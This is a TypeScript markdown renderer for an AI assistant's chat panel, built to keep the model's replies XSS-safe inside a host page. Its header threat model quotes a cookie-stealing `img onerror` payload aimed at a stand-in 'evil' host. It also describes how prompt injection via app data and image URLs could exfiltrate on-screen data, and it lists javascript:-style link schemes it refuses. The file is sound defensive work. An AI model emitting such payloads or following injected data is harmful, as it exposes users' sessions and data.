/**
 * The model's prose, as formatted DOM — and the reason it is DOM and not HTML.
 *
 * The transcript used to write every line with `textContent`, which is
 * XSS-proof by construction and also meant a reply containing `**bold**`, a
 * bullet list or a fenced code block arrived on screen as literal asterisks
 * and backticks. This file is the formatting; the whole of its design is about
 * not paying for it with the safety the old one had by accident.
 *
 * **WHERE THE CONTENT COMES FROM, WHICH IS THE WHOLE THREAT MODEL.** The text
 * here was written by a language model, which was reading the app's own screen
 * — somebody else's rows, somebody else's field values — and this panel is
 * mounted inside somebody else's page, where the host app's session cookie and
 * DOM are. So the hostile input is not hypothetical and not even unusual: a
 * contact whose name field is `<img src=x onerror=fetch('//evil/'+document.cookie)>`
 * reaches the model as part of a snapshot and can come back out in its prose,
 * with no attacker anywhere near this code. Prompt injection is the delivery
 * mechanism and the payload lands here.
 *
 * **WHAT SANITISES IT: NOTHING, BECAUSE THERE IS NO HTML TO SANITISE.** This
 * builds element nodes, one at a time, through `DocumentLike.createElement`,
 * and every scrap of model text reaches the page as a `textContent`
 * assignment on a fresh leaf element. No `innerHTML`, no
 * `insertAdjacentHTML`, no `DOMParser`, no template string that becomes
 * markup, and therefore no sanitiser to be configured wrongly, kept up to
 * date, or bypassed by the next published parser-differential bug. A `<img
 * onerror=...>` in the model's reply becomes the eighteen visible characters
 * `<img onerror=...>`, because `textContent` is a text sink and the HTML
 * parser is never invited.
 *
 * That is not merely a convention here, it is enforced by the type system and
 * by this package's own dependency rule. The only element surface this file
 * can reach is `ElementLike` in `dom.ts` — `className`, `textContent`,
 * `setAttribute`, `appendChild`, `addEventListener` — which has no
 * HTML-string sink on it at all. Adding one would mean editing `dom.ts`, which
 * is deliberately the list of what this package is allowed to assume about a
 * browser, and growing `test/fake-dom.ts` to match. There is no quiet way to
 * introduce an HTML string into this path.
 *
 * **THE THREE PLACES A TEXT SINK IS NOT ENOUGH**, because an inert string in
 * the wrong attribute is still an executable thing:
 *
 *   1. `href`. `textContent` cannot save a link, because the danger is in the
 *      attribute and not in the text. Every destination goes through
 *      `safeHref`, which allows `http:`, `https:` and `mailto:` and nothing
 *      else — see there for why relative destinations are refused too, which
 *      is a decision about this panel's situation rather than about safety.
 *   2. Raw HTML blocks. Real markdown passes HTML through; this does not, ever
 *      and un-optionally. There is no flag.
 *   3. Images. `![alt](url)` renders the ALT TEXT and never an `<img>`. An
 *      image whose URL the model chose is a GET request to a server the model
 *      chose, made from the host page, the moment the panel paints — an
 *      exfiltration channel that needs no click and no script. The one thing
 *      worth smuggling out that way is whatever the model just read off the
 *      person's screen, which is the data this feature exists to show them.
 *
 * `test/markdown.test.ts` is the other half of this file. It renders a corpus
 * of hostile strings and asserts, for every node produced, that no element is
 * an `img`/`script`/`iframe`/`object`/`style`, that no attribute outside a
 * tiny allowlist is ever set, and that no `href` carries a scheme outside the
 * three. Those are properties of the whole output rather than of one case, so
 * a new feature added here without a thought for safety fails them.
 *
 * **WHY A HAND-ROLLED SUBSET AND NOT A DEPENDENCY.** `packages/driverkit` has
 * exactly one dependency and it is `@types/node`; nothing is emitted into a
 * page bundle by any of it. The posture is not "small dependencies are fine",
 * it is "a page that imports this gets this and nothing else", and that is the
 * promise a consumer is buying. But the size argument is the weaker one and
 * would not be enough on its own — a 10KB parser is affordable. The real
 * argument is the shape of the risk:
 *
 *   - Every general markdown parser renders HTML, because markdown has HTML in
 *     it. Taking one means taking its string output, which means taking a
 *     sanitiser beside it, which means the safety of this panel becomes a
 *     correct configuration of two libraries and stays correct only as long as
 *     both keep their promises. The documented history of that combination is
 *     a steady supply of parser-differential bypasses. Here there is no string
 *     stage, so there is no bypass to find.
 *   - A parser with a plugin ecosystem is a parser whose output shape is a
 *     moving target, and this one's output has to be checkable node by node by
 *     a test.
 *
 * **THE SUBSET, STATED EXACTLY**, so nobody has to read the code to know what
 * a model can and cannot use. Blocks: paragraphs separated by a blank line,
 * ATX headings `#` to `######`, fenced code with ``` or ~~~ and an optional
 * language, unordered lists (`-`, `*`, `+`), ordered lists (`1.`, `1)`),
 * nesting to three levels by indent, blockquotes, and thematic breaks.
 * Inline: code spans, `**strong**`, `*emphasis*`, `~~strikethrough~~`,
 * `[text](url)`, backslash escapes, and a soft line break as a real line
 * break. Images degrade to their alt text. Everything else — HTML, tables,
 * reference links, footnotes, autolinks, setext headings, nested fences inside
 * list items — is prose, shown as typed.
 *
 * Tables are the one real omission and the omission is on purpose: the panel's
 * floor is 280px wide (see `size.ts`) and a three-column table at 280px is
 * either a horizontal scrollbar or a column of single letters. The app's own
 * screen is where rows belong, and the model is already looking at it.
 *
 * **IT DOES NOT STREAM, AND NOTHING HERE PRETENDS TO.** `drive` hands the
 * panel a whole assistant turn through `onSay`; there is no token stream to
 * reach this file, so there is no half-written `**` or unterminated fence to
 * cope with mid-render and no block memoisation worth having. An unterminated
 * fence at the END of the input — which a truncated reply really does produce
 * — is closed implicitly, because showing the code is better than showing the
 * backticks.
 */

import type { DocumentLike, ElementLike } from "./dom.ts";

/**
 * How many elements one reply may produce before the rest is shown as text.
 *
 * Not a performance tuning number: it is the one denial-of-service shape this
 * file has. A reply is bounded by whatever the model will emit, and a few
 * thousand characters of `*a*b*c*` is a few thousand elements, built
 * synchronously, inside the host app's page. Four thousand is far more
 * structure than a 380px panel can show and small enough that building it is
 * not something anybody notices. Past it the remainder of the input lands in
 * one text node, which is unformatted and still readable — the failure mode is
 * ugly rather than broken.
 */
export const NODE_BUDGET = 4000;

/** How deep emphasis may nest before the rest of a run is taken as literal.
 *  A bound on the recursion, so no input can make this file recur on itself
 *  without consuming characters. */
const MAX_DEPTH = 6;

/** How many levels of list indent get their own list. Deeper items join the
 *  third level: at 280px a fourth indent is most of the panel's width spent on
 *  nothing. */
const MAX_LIST_DEPTH = 3;

/**
 * The schemes a link may use.
 *
 * `http` and `https` because that is what a link is for, and `mailto` because
 * a model answering "who owns this account" naturally writes one and it opens
 * a mail client rather than running anything.
 *
 * Everything else is refused, and the list is a list rather than a regular
 * expression because the interesting cases are the ones a pattern written in a
 * hurry lets through: `javascript:` and `data:` are the famous two, but
 * `vbscript:`, `blob:`, `filesystem:`, and whatever an app has registered its
 * own handler for are all live in some browser somewhere. An allowlist is
 * wrong only in the direction of refusing a link somebody wanted; a denylist
 * is wrong in the direction that matters.
 */
export const LINK_SCHEMES: readonly string[] = ["http:", "https:", "mailto:"];

/**
 * A destination this panel is willing to put in an `href`, or null.
 *
 * **Relative and fragment destinations are refused along with the dangerous
 * ones, and that is a decision about this panel rather than about safety.**
 * `/settings`, `?q=1` and `#top` are all perfectly safe URLs and all of them
 * resolve against the HOST APP's page — so a model that writes one has written
 * a link that navigates the app out from under a run in flight, losing the
 * transcript, the conversation and whatever the agent was halfway through. A
 * chat panel is not allowed to be a navigation hazard in somebody else's app.
 * The label still shows; only the anchor is withheld.
 *
 * **The whitespace strip is load-bearing and not tidying.** A browser removes
 * ASCII whitespace and control characters while parsing a URL, so
 * `java\tscript:alert(1)` and `java\nscript:alert(1)` are live `javascript:`
 * URLs once they reach an `href`. Stripping first is what makes the scheme
 * this function reads the same scheme the browser will read. Legitimate URLs
 * are unaffected: a real space in a destination is `%20`.
 *
 * HTML entities need no handling and get none. `setAttribute` takes a literal
 * string and the HTML parser is never involved, so `&#106;avascript:` stays
 * eleven characters of a scheme that does not exist, and is refused as one.
 */
export function safeHref(raw: string): string | null {
  // Every ASCII whitespace and control character, anywhere in the string, for
  // the reason above. `\u007f` included: it is a control character the URL
  // parser also drops.
  const flat = raw.replace(/[\u0000-\u0020\u007f]+/g, "");
  if (flat === "") return null;
  const colon = flat.indexOf(":");
  // No colon at all is a relative URL: refused, see above.
  if (colon <= 0) return null;
  const head = flat.slice(0, colon);
  // A colon AFTER a path, query or fragment separator is not a scheme —
  // `notes/2024:final` is a relative path with a colon in it — and a relative
  // path is refused too, so this is one check doing both jobs.
  if (/[/?#\\]/.test(head)) return null;
  // A scheme is `ALPHA *( ALPHA / DIGIT / "+" / "-" / "." )`. Anything else in
  // front of a colon is not a scheme, which means the URL is relative.
  if (!/^[a-zA-Z][a-zA-Z0-9+.-]*$/.test(head)) return null;
  if (!LINK_SCHEMES.includes(`${head.toLowerCase()}:`)) return null;
  // Quotes and angle brackets, refused even though they CANNOT hurt anything
  // here: `setAttribute` takes a literal string, so `https://a" onload="x` is
  // an odd URL and nothing more. It is refused because the day somebody
  // reaches for a template string in this file — a `srcset`, a CSS
  // `background-image`, a copy-the-link affordance that builds markup — that
  // destination becomes an attribute break, and the whole safety argument of
  // this file rests on a property nobody has to remember. A real URL
  // percent-encodes all five, so nothing legitimate is lost.
  if (/["'<>`]/.test(flat)) return null;
  return flat;
}

export interface MarkdownOptions {
  /**
   * Put a code block's text on the clipboard.
   *
   * Taken from assistant-ui, which puts a language label and a copy button in
   * a header above every fenced block: code in a chat panel exists to be moved
   * somewhere else, and a 280px column is the worst place in the world to
   * select text by dragging.
   *
   * Injected rather than reached for, like everything else this package
   * touches in a browser. `navigator.clipboard` is a global, it is absent on
   * an insecure origin, and the host app may well have its own idea of how
   * copying works; a panel that assumed it would be a panel with a dead button
   * in it on plain HTTP. **When it is absent no button is drawn at all**,
   * which is the honest version of the same fact — see the standing argument
   * in `css.ts` about controls that silently do nothing.
   *
   * It may return a promise, and `writeText` does: a refusal arrives as a
   * rejection and not as a throw, so a copy button that only watched for a
   * throw said "Copied" over a write that never landed. See `tryCopy`, which
   * is what every button in this package presses through.
   */
  copy?: (text: string) => unknown;
}

/**
 * Copy, and tell the caller whether it actually happened.
 *
 * **The reason this is a function and not four lines at each button.** A
 * clipboard write fails in two different shapes: `navigator.clipboard` can
 * throw synchronously, and `writeText` REJECTS when the document is not
 * focused or the permission was declined. A button that wrapped the call in a
 * `try` caught the first and reported success for the second — which is the
 * one failure mode worth more than the feature, because a person who was told
 * "Copied" pastes stale clipboard content into an issue and never learns that
 * this panel was the liar.
 *
 * `report` is called exactly once, and the rejection is consumed here, so no
 * unhandled rejection from a chat panel's button reaches the host app's
 * console. An injected `copy` that returns nothing is reported as a success
 * immediately, which is the only honest answer about a function that told us
 * nothing.
 */
export function tryCopy(
  copy: (text: string) => unknown,
  text: string,
  report: (ok: boolean) => void,
): void {
  let out: unknown;
  try {
    out = copy(text);
  } catch {
    report(false);
    return;
  }
  const then = (out as PromiseLike<void> | null)?.then;
  if (typeof then === "function") {
    then.call(out as PromiseLike<void>, () => report(true), () => report(false));
    return;
  }
  report(true);
}

/** Every element tag this file will ever create. Exported so the safety test
 *  can assert the rendered tree against it rather than against a list of its
 *  own that would drift. Note what is not here: no `img`, `script`, `iframe`,
 *  `object`, `embed`, `style`, `link`, `form` or `input`. */
export const MARKDOWN_TAGS: readonly string[] = [
  "div", "span", "p", "pre", "code", "ul", "ol", "li",
  "strong", "em", "s", "a", "br", "hr", "blockquote", "button",
];

/** Every attribute name this file will ever set, for the same reason. */
export const MARKDOWN_ATTRS: readonly string[] = [
  "href", "target", "rel", "referrerpolicy", "type", "aria-label", "data-level",
];

/**
 * Render `text` as markdown into `parent`.
 *
 * `parent` rather than a returned node, so the caller keeps ownership of the
 * transcript line it is filling and of the class on it — the widget's `post`
 * has to be the single door into the log, because a line that skipped it is a
 * line "clear conversation" cannot clear.
 */
export function renderMarkdown(
  doc: DocumentLike,
  parent: ElementLike,
  text: string,
  options: MarkdownOptions = {},
): void {
  const ctx: Ctx = { doc, options, left: NODE_BUDGET };
  for (const block of blocks(text.replace(/\r\n?/g, "\n"))) {
    if (ctx.left <= 0) break;
    emit(ctx, parent, block);
  }
}

// ---- the block grammar ---------------------------------------------------

interface Ctx {
  doc: DocumentLike;
  options: MarkdownOptions;
  /** Elements still allowed. See `NODE_BUDGET`. */
  left: number;
}

type Block =
  | { kind: "p"; text: string }
  | { kind: "h"; level: number; text: string }
  | { kind: "code"; lang: string; text: string }
  | { kind: "quote"; text: string }
  | { kind: "hr" }
  | { kind: "list"; ordered: boolean; items: Item[] };

/** One list item: its inline text and any list nested under it. */
interface Item {
  text: string;
  children?: { ordered: boolean; items: Item[] };
}

/** A fence opener, which is also its own closer's pattern. Up to three spaces
 *  of indent, because that is where CommonMark stops calling it a fence. */
const FENCE = /^ {0,3}(`{3,}|~{3,})[ \t]*([^\s`]*)[^\n]*$/;
const HEADING = /^ {0,3}(#{1,6})(?:[ \t]+(.*?))?[ \t]*#*[ \t]*$/;
/** Three or more of one of `-`, `*`, `_`, with only spaces between. Tested
 *  BEFORE the list patterns, because `- - -` and `***` match both and a rule
 *  is what the person meant. */
const RULE = /^ {0,3}([-*_])(?:[ \t]*\1){2,}[ \t]*$/;
const BULLET = /^([ \t]*)([-*+])(?:[ \t]+(.*))?$/;
const NUMBER = /^([ \t]*)(\d{1,9})[.)](?:[ \t]+(.*))?$/;
const QUOTE = /^ {0,3}> ?(.*)$/;

function blocks(src: string): Block[] {
  const lines = src.split("\n");
  const out: Block[] = [];
  let i = 0;

  while (i < lines.length) {
    const line = lines[i]!;

    if (line.trim() === "") {
      i++;
      continue;
    }

    const fence = FENCE.exec(line);
    if (fence) {
      const mark = fence[1]!;
      const body: string[] = [];
      i++;
      // An unterminated fence runs to the end of the input, which is exactly
      // what a reply truncated mid-example looks like. Showing the code
      // without its closing backticks beats showing the backticks.
      while (i < lines.length) {
        const close = FENCE.exec(lines[i]!);
        if (
          close &&
          close[1]![0] === mark[0] &&
          close[1]!.length >= mark.length &&
          (close[2] ?? "") === ""
        ) {
          i++;
          break;
        }
        body.push(lines[i]!);
        i++;
      }
      out.push({ kind: "code", lang: lang(fence[2] ?? ""), text: body.join("\n") });
      continue;
    }

    const heading = HEADING.exec(line);
    if (heading) {
      const text = (heading[2] ?? "").trim();
      // `###` alone is a heading of nothing. Dropped rather than drawn as an
      // empty bold line with a rule under it.
      if (text !== "") out.push({ kind: "h", level: heading[1]!.length, text });
      i++;
      continue;
    }

    if (RULE.test(line)) {
      out.push({ kind: "hr" });
      i++;
      continue;
    }

    if (QUOTE.test(line)) {
      const body: string[] = [];
      while (i < lines.length) {
        const q = QUOTE.exec(lines[i]!);
        if (!q) break;
        body.push(q[1]!);
        i++;
      }
      out.push({ kind: "quote", text: body.join("\n").trim() });
      continue;
    }

    if (BULLET.test(line) || NUMBER.test(line)) {
      const rows: Array<{ depth: number; ordered: boolean; text: string }> = [];
      while (i < lines.length) {
        const row = listRow(lines[i]!);
        if (!row) break;
        rows.push(row);
        i++;
      }
      out.push(nest(rows));
      continue;
    }

    // A paragraph: every following line that does not start a block of its
    // own. Its soft line breaks are kept as line breaks rather than collapsed
    // into spaces, which is markdown's rule and the wrong one here — a model
    // that puts two facts on two lines meant two lines, and nobody writing
    // into a chat panel is wrapping prose to 80 columns.
    const body: string[] = [];
    while (i < lines.length) {
      const next = lines[i]!;
      if (
        next.trim() === "" ||
        FENCE.test(next) ||
        HEADING.test(next) ||
        RULE.test(next) ||
        QUOTE.test(next) ||
        BULLET.test(next) ||
        NUMBER.test(next)
      ) {
        break;
      }
      body.push(next.trim());
      i++;
    }
    out.push({ kind: "p", text: body.join("\n") });
  }

  return out;
}

function listRow(line: string): { depth: number; ordered: boolean; text: string } | null {
  const bullet = BULLET.exec(line);
  if (bullet) {
    return { depth: indent(bullet[1]!), ordered: false, text: bullet[3] ?? "" };
  }
  const numbered = NUMBER.exec(line);
  if (numbered) {
    return { depth: indent(numbered[1]!), ordered: true, text: numbered[3] ?? "" };
  }
  return null;
}

/** Indent depth in levels, counting a tab as four spaces and two spaces as a
 *  level. Two because that is what people and models actually type; four is
 *  the spec's number for a continuation line and nothing here has those. */
function indent(ws: string): number {
  const spaces = ws.replace(/\t/g, "    ").length;
  return Math.min(Math.floor(spaces / 2), MAX_LIST_DEPTH - 1);
}

/** Flat rows, by indent, into nested lists. The first row's `ordered` decides
 *  the whole level: a list that changes marker halfway down is one list as far
 *  as anybody reading it is concerned. */
function nest(rows: Array<{ depth: number; ordered: boolean; text: string }>): Block {
  const root: { ordered: boolean; items: Item[] } = {
    ordered: rows[0]?.ordered === true,
    items: [],
  };
  // One entry per open level. `stack[0]` is `root`.
  const stack: Array<{ ordered: boolean; items: Item[] }> = [root];

  for (const row of rows) {
    // Never deeper than one level past what is already open: a first item
    // indented by six spaces is one item, not three nested lists with two
    // empty parents.
    const depth = Math.min(row.depth, stack.length - 1);
    stack.length = depth + 1;
    let level = stack[depth]!;
    if (depth > 0 && level.items.length === 0) {
      // A nested level is created below by its parent, so this cannot happen;
      // the guard is here because `stack.length` arithmetic is the one thing
      // in this function that a future edit could get wrong quietly.
      level.ordered = row.ordered;
    }
    if (depth === stack.length - 1 && depth < row.depth && level.items.length > 0) {
      // Asked to go deeper than the stack allows and there is a parent item to
      // hang it on: open exactly one level.
      const parent = level.items[level.items.length - 1]!;
      const child = { ordered: row.ordered, items: [] as Item[] };
      parent.children = child;
      stack.push(child);
      level = child;
    }
    level.items.push({ text: row.text });
  }

  return { kind: "list", ordered: root.ordered, items: root.items };
}

/** A fence's info string, reduced to something safe to show as a label. It
 *  only ever becomes `textContent`, so this is about legibility and not about
 *  safety: a 400-character info string would be a 400-character label. */
function lang(info: string): string {
  return info.toLowerCase().replace(/[^a-z0-9+#._-]/g, "").slice(0, 12);
}

// ---- building the nodes --------------------------------------------------

function el(ctx: Ctx, tag: string, className?: string): ElementLike {
  ctx.left--;
  const node = ctx.doc.createElement(tag);
  if (className !== undefined) node.className = className;
  return node;
}

/** A run of text, as an element with `textContent` set.
 *
 *  A span and not a text node because `DocumentLike` has no `createTextNode`
 *  and is not going to get one: `textContent` on a freshly created leaf is the
 *  single narrowest text sink a DOM offers, every character of model output in
 *  this file goes through it, and one more element per run of plain text is a
 *  cheap price for there being exactly one way text reaches the page. */
function text(ctx: Ctx, parent: ElementLike, value: string): void {
  if (value === "") return;
  const node = el(ctx, "span");
  node.textContent = value;
  parent.appendChild(node);
}

function emit(ctx: Ctx, parent: ElementLike, block: Block): void {
  switch (block.kind) {
    case "p": {
      const p = el(ctx, "p", "dk-md-p");
      inline(ctx, p, block.text, 0);
      parent.appendChild(p);
      return;
    }
    case "h": {
      // A heading, drawn as structure and NOT as size. See `css.ts`: at the
      // 280px floor a 2em `#` is four words on three lines and pushes the
      // answer under the fold, so what a heading earns here is weight, a
      // little space above it, and a hairline on the top two levels. It is
      // also deliberately not an `h1`-`h6` element and carries no
      // `role="heading"`: this panel is a guest in somebody else's document
      // and a model's `#` is not an entry in that document's outline.
      const h = el(ctx, "div", "dk-md-h");
      h.setAttribute("data-level", String(block.level));
      inline(ctx, h, block.text, 0);
      parent.appendChild(h);
      return;
    }
    case "hr": {
      parent.appendChild(el(ctx, "hr", "dk-md-hr"));
      return;
    }
    case "quote": {
      const q = el(ctx, "blockquote", "dk-md-quote");
      inline(ctx, q, block.text, 0);
      parent.appendChild(q);
      return;
    }
    case "code": {
      parent.appendChild(codeBlock(ctx, block.lang, block.text));
      return;
    }
    case "list": {
      parent.appendChild(list(ctx, block.ordered, block.items));
      return;
    }
  }
}

/**
 * A fenced block: a header with the language and a copy button, then the code.
 *
 * The header is assistant-ui's idea and it survives the width test, which is
 * the only reason it is here: it is one short word and one small button on one
 * line, and at 280px it is still one line. Their syntax highlighting is not
 * here — see the report in `css.ts`'s sibling discussion — because a
 * highlighter is a dependency with a grammar per language and this package
 * ships with one dependency and it is `@types/node`.
 */
function codeBlock(ctx: Ctx, language: string, code: string): ElementLike {
  const wrap = el(ctx, "div", "dk-md-codewrap");
  const copy = ctx.options.copy;

  // No header at all when there is nothing to put in it: no language on the
  // fence and no way to copy. An empty strip above a code block is chrome
  // that says nothing.
  if (language !== "" || copy) {
    const head = el(ctx, "div", "dk-md-codehead");
    const label = el(ctx, "span", "dk-md-lang");
    label.textContent = language;
    head.appendChild(label);
    if (copy) {
      const button = el(ctx, "button", "dk-md-copy");
      button.setAttribute("type", "button");
      button.setAttribute("aria-label", "Copy this code");
      button.textContent = "Copy";
      button.addEventListener("click", () => {
        // A clipboard write can be refused — a document without focus, a
        // permission the person declined — and `tryCopy` is what tells the two
        // outcomes apart, including the refusal that arrives as a rejection
        // rather than a throw. The button says which one happened; a button
        // that said "Copied" either way would be the worst version of this
        // feature.
        tryCopy(copy, code, (ok) => {
          button.textContent = ok ? "Copied" : "Press to select";
        });
      });
      head.appendChild(button);
    }
    wrap.appendChild(head);
  }

  const pre = el(ctx, "pre", "dk-md-pre");
  const node = el(ctx, "code", "dk-md-code");
  // The one place in this file where a whole block of model text lands in a
  // single assignment, and the reason a code block is cheap: no inline
  // grammar runs inside a fence, so there is nothing to parse and nothing to
  // get wrong. Backticks, asterisks, angle brackets and all stay as typed.
  node.textContent = code;
  pre.appendChild(node);
  wrap.appendChild(pre);
  return wrap;
}

function list(ctx: Ctx, ordered: boolean, items: Item[]): ElementLike {
  const root = el(ctx, ordered ? "ol" : "ul", ordered ? "dk-md-ol" : "dk-md-ul");
  for (const item of items) {
    if (ctx.left <= 0) break;
    const li = el(ctx, "li", "dk-md-li");
    inline(ctx, li, item.text, 0);
    if (item.children && item.children.items.length > 0) {
      li.appendChild(list(ctx, item.children.ordered, item.children.items));
    }
    root.appendChild(li);
  }
  return root;
}

// ---- the inline grammar -------------------------------------------------

/** Characters a backslash may escape, which is markdown's own list. Outside
 *  it a backslash is a backslash — `C:\temp` should not lose its slash. */
const ESCAPABLE = "\\`*_~[]()#+-.!>{}|\"'";

/**
 * Walk one run of text, appending nodes to `parent`.
 *
 * A single left-to-right scan with no backtracking beyond the lookahead each
 * construct needs, so the work is linear in the input and no pattern here can
 * be made to run away on a crafted string. `depth` bounds the recursion that
 * emphasis and link labels introduce; past it a delimiter is just a character,
 * which is the behaviour a reader cannot tell from correct anyway.
 */
function inline(ctx: Ctx, parent: ElementLike, src: string, depth: number): void {
  let buf = "";
  let i = 0;

  const flush = (): void => {
    if (buf === "") return;
    text(ctx, parent, buf);
    buf = "";
  };

  while (i < src.length) {
    if (ctx.left <= 0) {
      // Out of budget: the rest arrives as one run of plain text, which is
      // unformatted and still every character the model wrote.
      buf += src.slice(i);
      break;
    }
    const ch = src[i]!;

    if (ch === "\\" && i + 1 < src.length && ESCAPABLE.includes(src[i + 1]!)) {
      buf += src[i + 1];
      i += 2;
      continue;
    }

    if (ch === "\n") {
      flush();
      parent.appendChild(el(ctx, "br"));
      i++;
      continue;
    }

    if (ch === "`") {
      const span = codeSpan(src, i);
      if (span) {
        flush();
        const node = el(ctx, "code", "dk-md-tt");
        node.textContent = span.code;
        parent.appendChild(node);
        i = span.end;
        continue;
      }
      buf += ch;
      i++;
      continue;
    }

    // An image, which is rendered as its alt text and never as an `<img>`. See
    // the header: an image URL the model chose is a request the panel makes to
    // a server the model chose, carrying whatever the model just read off
    // somebody's screen, with no click involved.
    if (ch === "!" && src[i + 1] === "[") {
      const link = linkAt(src, i + 1);
      if (link) {
        flush();
        const alt = el(ctx, "span", "dk-md-img");
        // The destination is deliberately not shown. Naming it would turn a
        // refused image into a piece of text whose whole purpose is to get
        // somebody to fetch it by hand.
        alt.textContent = link.label.trim() === "" ? "[image]" : `[image: ${link.label}]`;
        parent.appendChild(alt);
        i = link.end;
        continue;
      }
      buf += ch;
      i++;
      continue;
    }

    if (ch === "[" && depth < MAX_DEPTH) {
      const link = linkAt(src, i);
      if (link) {
        const href = safeHref(link.href);
        flush();
        if (href === null) {
          // The label survives and the anchor does not. Nothing is said about
          // why: a note reading "link removed" beside a plausible sentence is
          // an invitation to go and find the URL, and the refused destination
          // is exactly what must not be put in front of somebody.
          inline(ctx, parent, link.label, depth + 1);
        } else {
          const a = el(ctx, "a", "dk-md-a");
          a.setAttribute("href", href);
          // A new tab, always, and this is the half of link safety that is
          // about the panel rather than about scripts: the host app is
          // mid-drive, with a transcript and a conversation in memory, and a
          // link that navigated it away would throw all of that out.
          a.setAttribute("target", "_blank");
          // `noopener` so the opened page gets no handle on this one;
          // `noreferrer` and `referrerpolicy` so the host app's URL — which
          // may be `/accounts/4812/contacts` — is not handed to a destination
          // the model chose. assistant-ui makes the same call for the images
          // it does load.
          a.setAttribute("rel", "noopener noreferrer nofollow");
          a.setAttribute("referrerpolicy", "no-referrer");
          inline(ctx, a, link.label, depth + 1);
          parent.appendChild(a);
        }
        i = link.end;
        continue;
      }
      buf += ch;
      i++;
      continue;
    }

    if (depth < MAX_DEPTH) {
      const run = emphasisAt(src, i);
      if (run) {
        flush();
        const node = el(ctx, run.tag, run.className);
        inline(ctx, node, run.inner, depth + 1);
        parent.appendChild(node);
        i = run.end;
        continue;
      }
    }

    buf += ch;
    i++;
  }

  flush();
}

/** A code span starting at `at`, with its delimiter run matched exactly: a
 *  run of n backticks closes on the next run of exactly n, which is how a span
 *  can contain a backtick. */
function codeSpan(src: string, at: number): { code: string; end: number } | null {
  let open = 0;
  while (src[at + open] === "`") open++;
  let i = at + open;
  while (i < src.length) {
    if (src[i] !== "`") {
      i++;
      continue;
    }
    let run = 0;
    while (src[i + run] === "`") run++;
    if (run === open) {
      let code = src.slice(at + open, i);
      // CommonMark: one space either side is stripped, so `` ` `` can hold a
      // backtick without it touching the border.
      if (code.length > 2 && code.startsWith(" ") && code.endsWith(" ") && code.trim() !== "") {
        code = code.slice(1, -1);
      }
      return { code, end: i + run };
    }
    i += run;
  }
  return null;
}

/** `[label](destination "title")` at `at`. The title is parsed only so that it
 *  is not mistaken for part of the destination, and is then discarded: a
 *  tooltip whose text the model chose is a place to put a sentence a person
 *  will read as the panel's own. */
function linkAt(src: string, at: number): { label: string; href: string; end: number } | null {
  if (src[at] !== "[") return null;
  // Matching bracket, counting nesting so `[see [this]](url)` finds the right
  // one, and honouring backslash escapes so `[a\]b](url)` does too.
  let depth = 0;
  let close = -1;
  for (let i = at; i < src.length; i++) {
    const ch = src[i]!;
    if (ch === "\\") {
      i++;
      continue;
    }
    if (ch === "[") depth++;
    else if (ch === "]") {
      depth--;
      if (depth === 0) {
        close = i;
        break;
      }
    }
  }
  if (close === -1 || src[close + 1] !== "(") return null;

  let end = -1;
  let paren = 0;
  for (let i = close + 1; i < src.length; i++) {
    const ch = src[i]!;
    if (ch === "\\") {
      i++;
      continue;
    }
    // A destination may not span a line. Stopping here is what keeps a stray
    // `(` from swallowing the rest of a reply into a link that is not one.
    if (ch === "\n") return null;
    if (ch === "(") paren++;
    else if (ch === ")") {
      paren--;
      if (paren === 0) {
        end = i;
        break;
      }
    }
  }
  if (end === -1) return null;

  const inner = src.slice(close + 2, end).trim();
  // The title, when there is one, is whatever follows the first whitespace and
  // is quoted. Split on the first whitespace either way: a destination with a
  // raw space in it is not a destination.
  const space = inner.search(/\s/);
  let href = space === -1 ? inner : inner.slice(0, space);
  // `<...>` around a destination is markdown's way of allowing a space in one.
  // The brackets are stripped; the space is not re-allowed, because
  // `safeHref` strips whitespace anyway and a URL with a real space in it is
  // one a browser is about to rewrite.
  if (href.startsWith("<") && href.endsWith(">")) href = href.slice(1, -1);
  return { label: src.slice(at + 1, close), href, end: end + 1 };
}

/** Whether the character at `i` can open or close a delimiter run, which is
 *  what keeps `accept_selected_rows` from turning into one italic word.
 *
 *  CommonMark's flanking rules, reduced to the part that matters at this size:
 *  a delimiter must have non-space on the inside, and `_` must additionally
 *  have non-word on the outside. The `*` form is left alone intra-word because
 *  `a*b*c` is emphasis in every renderer and nobody writes identifiers that
 *  way; `_` is the one people get bitten by. */
function word(ch: string | undefined): boolean {
  return ch !== undefined && /[A-Za-z0-9]/.test(ch);
}

function emphasisAt(
  src: string,
  at: number,
): { tag: string; className: string; inner: string; end: number } | null {
  const ch = src[at]!;
  if (ch !== "*" && ch !== "_" && ch !== "~") return null;

  let run = 0;
  while (src[at + run] === ch) run++;

  // `~` is strikethrough and only in its doubled form. A single `~` is a
  // tilde, which is what it is in a path.
  if (ch === "~") {
    if (run < 2) return null;
    const found = closer(src, at + 2, "~~");
    return found === -1
      ? null
      : { tag: "s", className: "dk-md-s", inner: src.slice(at + 2, found), end: found + 2 };
  }

  const open = run >= 2 ? 2 : 1;
  const mark = ch.repeat(open);

  // Nothing between the delimiters, or whitespace immediately inside: not a
  // delimiter run at all. `** bold **` is four asterisks and two spaces.
  if (src[at + open] === undefined || /\s/.test(src[at + open]!)) return null;
  // `_` must not open inside a word. See `word`.
  if (ch === "_" && word(src[at - 1])) return null;

  const found = closer(src, at + open, mark);
  if (found === -1) return null;
  // Whitespace immediately before the closer, same rule from the other side.
  if (/\s/.test(src[found - 1] ?? " ")) return null;
  if (ch === "_" && word(src[found + open])) return null;

  const inner = src.slice(at + open, found);
  if (inner === "") return null;
  return open === 2
    ? { tag: "strong", className: "dk-md-b", inner, end: found + 2 }
    : { tag: "em", className: "dk-md-i", inner, end: found + 1 };
}

/** The first `mark` at or after `from` that is not inside a code span and not
 *  escaped, or -1. Code spans are skipped because `**` inside backticks is two
 *  asterisks, and a closer found in there would cut the span in half. */
function closer(src: string, from: number, mark: string): number {
  for (let i = from; i < src.length; i++) {
    const ch = src[i]!;
    if (ch === "\\") {
      i++;
      continue;
    }
    if (ch === "`") {
      const span = codeSpan(src, i);
      if (span) {
        i = span.end - 1;
        continue;
      }
    }
    // A delimiter run longer than the mark is still a closer — `**a***` closes
    // the strong and leaves an asterisk — so this is a prefix test and not an
    // equality one.
    if (src.startsWith(mark, i)) {
      // `*` closing a single-asterisk run must not be the first of a `**`
      // pair that opens something, but at this size that distinction is
      // invisible and the simpler rule reads the same: first match wins.
      return i;
    }
  }
  return -1;
}
